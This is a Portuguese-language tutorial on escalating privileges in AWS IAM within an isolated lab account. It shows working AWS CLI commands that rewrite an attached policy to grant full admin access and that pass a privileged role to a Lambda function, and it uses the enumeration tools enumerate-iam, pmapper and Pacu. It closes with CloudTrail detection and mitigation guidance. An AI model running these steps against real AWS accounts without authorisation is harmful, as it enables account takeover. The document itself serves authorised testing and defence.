---
title: "Escalonamento de Privilégios no AWS IAM — Abusando de Políticas Mal Configuradas"
date: 2026-12-31
description: "Como um avaliador autorizado identifica e explora caminhos de escalonamento de privilégios no AWS IAM (iam:CreatePolicyVersion, iam:PassRole, sts:AssumeRole) em um laboratório próprio e, acima de tudo, como o time de defesa fecha esses caminhos."
category: cloud
os: [all]
difficulty: hard
mitre_tactic: TA0004
mitre_technique: T1098
tags: [aws, iam, cloud, privesc, passrole, pacu, blue-team]
status: published
lang: pt
readingTime: 11
---

<div class="callout callout-danger">
  <div class="callout-title">☠ APENAS PARA USO AUTORIZADO</div>
  <div class="callout-body">
    As técnicas abaixo só devem ser executadas em contas AWS da sua própria organização ou com autorização formal por escrito. Enumerar ou abusar de permissões em contas de terceiros é crime. Todos os nomes, ARNs e credenciais neste artigo são fictícios (sufixo EXEMPLO) e os exemplos usam uma conta de laboratório isolada.
  </div>
</div>

## O que é escalonamento de privilégios no IAM?

No AWS, quase nunca se "explora" o IAM — abusa-se dele. O serviço faz exatamente o que a política diz; o problema é que políticas costumam conceder permissões que, encadeadas, permitem a uma identidade de baixo privilégio reescrever as próprias permissões ou assumir uma role mais poderosa. O trabalho pioneiro da Rhino Security Labs catalogou mais de vinte dessas combinações, todas públicas e bem documentadas.

Do ponto de vista do MITRE ATT&CK, isso corresponde a `T1098 — Account Manipulation`, dentro da tática de Escalonamento de Privilégios (`TA0004`). O objetivo aqui é mostrar como um avaliador autorizado mapeia esses caminhos em um laboratório próprio e, sobretudo, como o time de defesa os elimina.

## Lab Setup

Monte tudo em uma conta AWS de teste, fora de produção. Crie um usuário propositalmente mal configurado (`victima-exemplo`) e nunca aponte nada para recursos que não sejam seus.

- Uma conta AWS sandbox com acesso administrativo apenas para você montar o cenário.
- AWS CLI v2 configurada com um perfil de laboratório.
- Um usuário de baixo privilégio com uma política "quase inofensiva" para servir de ponto de partida.

```bash
# Perfil de laboratório isolado
aws configure --profile lab-exemplo

# Cria o usuário "vítima" de baixo privilégio
aws iam create-user --user-name victima-exemplo --profile lab-exemplo
aws iam create-access-key --user-name victima-exemplo --profile lab-exemplo
# Guarde o AccessKeyId/SecretAccessKey EXEMPLO em um perfil separado: lab-victima
```

A política concedida ao usuário parece modesta, mas contém uma permissão perigosa (`iam:CreatePolicyVersion`):

```json
{
  "Version": "2012-10-17",
  "Statement": [{
    "Effect": "Allow",
    "Action": ["iam:CreatePolicyVersion", "iam:ListAttachedUserPolicies"],
    "Resource": "*"
  }]
}
```

## Passo 1 — Enumerar as permissões da identidade atual

A primeira pergunta de todo avaliador é: *o que esta credencial pode fazer?* Comece confirmando quem você é e quais políticas estão anexadas.

```bash
# Quem é esta credencial?
aws sts get-caller-identity --profile lab-victima

# Quais políticas gerenciadas estão anexadas ao usuário?
aws iam list-attached-user-policies \
  --user-name victima-exemplo --profile lab-victima
```

Para automatizar o inventário de permissões reais (incluindo as negadas por falta de acesso), a comunidade usa o `enumerate-iam`, que testa milhares de chamadas somente-leitura e revela a superfície disponível:

```bash
# Ferramenta pública — somente leitura, aponte apenas para sua conta
python3 enumerate-iam.py \
  --access-key AKIAEXEMPLO0000000000 \
  --secret-key EXEMPLOsecretKeyFicticia000000000000000000
```

## Passo 2 — Identificar os caminhos de escalonamento

Com as permissões em mãos, procure as combinações que a Rhino Security Labs documentou. Ferramentas de postura mapeiam isso automaticamente. O `pmapper` constrói um grafo de identidades e calcula quem consegue chegar a admin:

```bash
# Monta o grafo da conta e consulta caminhos de escalonamento
pmapper --profile lab-exemplo graph create
pmapper --profile lab-exemplo query \
  "preset privesc victima-exemplo"
```

As permissões perigosas mais comuns incluem:

| Permissão | Abuso | Pré-requisito |
|---|---|---|
| `iam:CreatePolicyVersion` | Reescrever uma política para `"*":"*"` | Política gerenciada anexada |
| `iam:PassRole` + `lambda:CreateFunction` | Executar código com uma role privilegiada | Role assumível por lambda |
| `iam:AttachUserPolicy` | Anexar `AdministratorAccess` a si mesmo | — |
| `sts:AssumeRole` | Assumir uma role com trust mal configurada | Trust policy permissiva |

## Passo 3 — Abusar de `iam:CreatePolicyVersion`

Este é o caminho mais limpo. A API `CreatePolicyVersion` permite publicar uma nova versão de uma política *já anexada* ao próprio usuário — e, com `--set-as-default`, torná-la ativa. Basta reescrever a política para conceder tudo.

```bash
# Nova versão que concede acesso total — exemplo didático de como NÃO deixar a conta
cat > admin-exemplo.json <<'EOF'
{
  "Version": "2012-10-17",
  "Statement": [{ "Effect": "Allow", "Action": "*", "Resource": "*" }]
}
EOF

aws iam create-policy-version \
  --policy-arn arn:aws:iam::111122223333:policy/victima-policy-EXEMPLO \
  --policy-document file://admin-exemplo.json \
  --set-as-default \
  --profile lab-victima
```

A partir daqui, a credencial que só podia criar versões de política passa a ser administradora da conta. Em uma avaliação real, documente o achado com uma chamada benigna (por exemplo, `aws iam list-users`) e **não** crie recursos novos.

## Passo 4 — Abusar de `iam:PassRole` + Lambda

Quando o usuário pode passar uma role para um serviço e criar uma função Lambda, ele executa código *com os privilégios daquela role* — mesmo sem ter as permissões diretamente.

```bash
# Cria uma função que assume a role privilegiada e devolve credenciais temporárias
aws lambda create-function \
  --function-name escala-exemplo \
  --runtime python3.12 --handler index.handler \
  --role arn:aws:iam::111122223333:role/lambda-admin-role-EXEMPLO \
  --zip-file fileb://payload.zip \
  --profile lab-victima
```

<div class="callout callout-info">
  <div class="callout-title">ℹ INFO</div>
  <div class="callout-body">
    Em um engajamento autorizado, pare na prova de conceito. Demonstrar que a role <em>pode</em> ser assumida já comprova o caminho; não é preciso usar os privilégios para tocar em dados reais da organização.
  </div>
</div>

Para orquestrar a enumeração e a exploração de forma estruturada, o framework `Pacu` (Rhino Security Labs) reúne módulos como `iam__enum_permissions` e `iam__privesc_scan`, sempre apontados apenas para contas autorizadas:

```bash
# Framework de pentest AWS — somente contas próprias/autorizadas
pacu
# > import_keys lab-victima
# > run iam__enum_permissions
# > run iam__privesc_scan
```

## Detecção & Mitigação

Visão blue team — como enxergar e fechar esses caminhos antes que virem incidente.

| Indicador / Sinal | Fonte | Correção |
|---|---|---|
| `CreatePolicyVersion` com `--set-as-default` | CloudTrail `eventName=CreatePolicyVersion` | Remover a permissão; usar políticas versionadas controladas por IaC |
| `PassRole` para role admin | CloudTrail + IAM Access Analyzer | Restringir `iam:PassRole` por `Condition` (role específica) |
| `AttachUserPolicy` de `AdministratorAccess` | CloudTrail `eventName=AttachUserPolicy` | Negar via SCP; exigir aprovação |
| `AssumeRole` inesperado | CloudTrail `eventName=AssumeRole` | Endurecer trust policies; `sts:ExternalId` |
| Enumeração em massa (`enumerate-iam`) | CloudTrail `AccessDenied` em volume | Alertar em picos de `AccessDenied` por identidade |

Correções essenciais, em ordem de prioridade:

```bash
# 1) Restringir iam:PassRole a uma role específica, nunca "*"
cat > passrole-restrito.json <<'EOF'
{
  "Version": "2012-10-17",
  "Statement": [{
    "Effect": "Allow",
    "Action": "iam:PassRole",
    "Resource": "arn:aws:iam::111122223333:role/app-role-especifica-EXEMPLO",
    "Condition": { "StringEquals": { "iam:PassedToService": "lambda.amazonaws.com" } }
  }]
}
EOF

# 2) Bloquear ações de escalonamento na organização inteira via SCP
#    (ex.: negar iam:CreatePolicyVersion e iam:AttachUserPolicy fora de uma role de admin)
```

Boas práticas adicionais: adotar **least privilege** revisado por IaC (Terraform/CloudFormation), ativar o **IAM Access Analyzer** para encontrar acessos excessivos e trust policies abertas, aplicar **SCPs** que neguem ações de automanipulação do IAM, exigir **permission boundaries** em identidades de aplicação e centralizar o **CloudTrail** com alertas sobre as APIs sensíveis listadas acima.

## Resumo

| Fase | Objetivo |
|---|---|
| Enumeração | Descobrir o que a credencial atual pode fazer |
| Mapeamento | Identificar caminhos de privesc (`pmapper`, Rhino DB) |
| Exploração | Provar o caminho (`CreatePolicyVersion`, `PassRole`) |
| Documentação | Registrar evidência benigna, sem tocar em dados |
| Mitigação | `PassRole` condicional, SCPs, boundaries, Access Analyzer |
| Reteste | Confirmar que o caminho não funciona mais |

A maioria dos escalonamentos no IAM nasce de uma única permissão perigosa deixada em uma política "temporária". Tratar o IAM como código auditável — com least privilege, Access Analyzer e revisão contínua — elimina a classe inteira de problema antes que ela se torne um caminho até o admin.

<div class="callout callout-danger">
  <div class="callout-title">☠ Aviso Legal</div>
  <div class="callout-body">
    Este material é educacional e defensivo. Enumerar ou abusar de permissões em contas AWS que não pertencem a você, sem autorização formal, é ilegal na maioria das jurisdições. Use apenas em ambientes próprios ou em engajamentos de segurança com contrato e escopo definidos.
  </div>
</div>
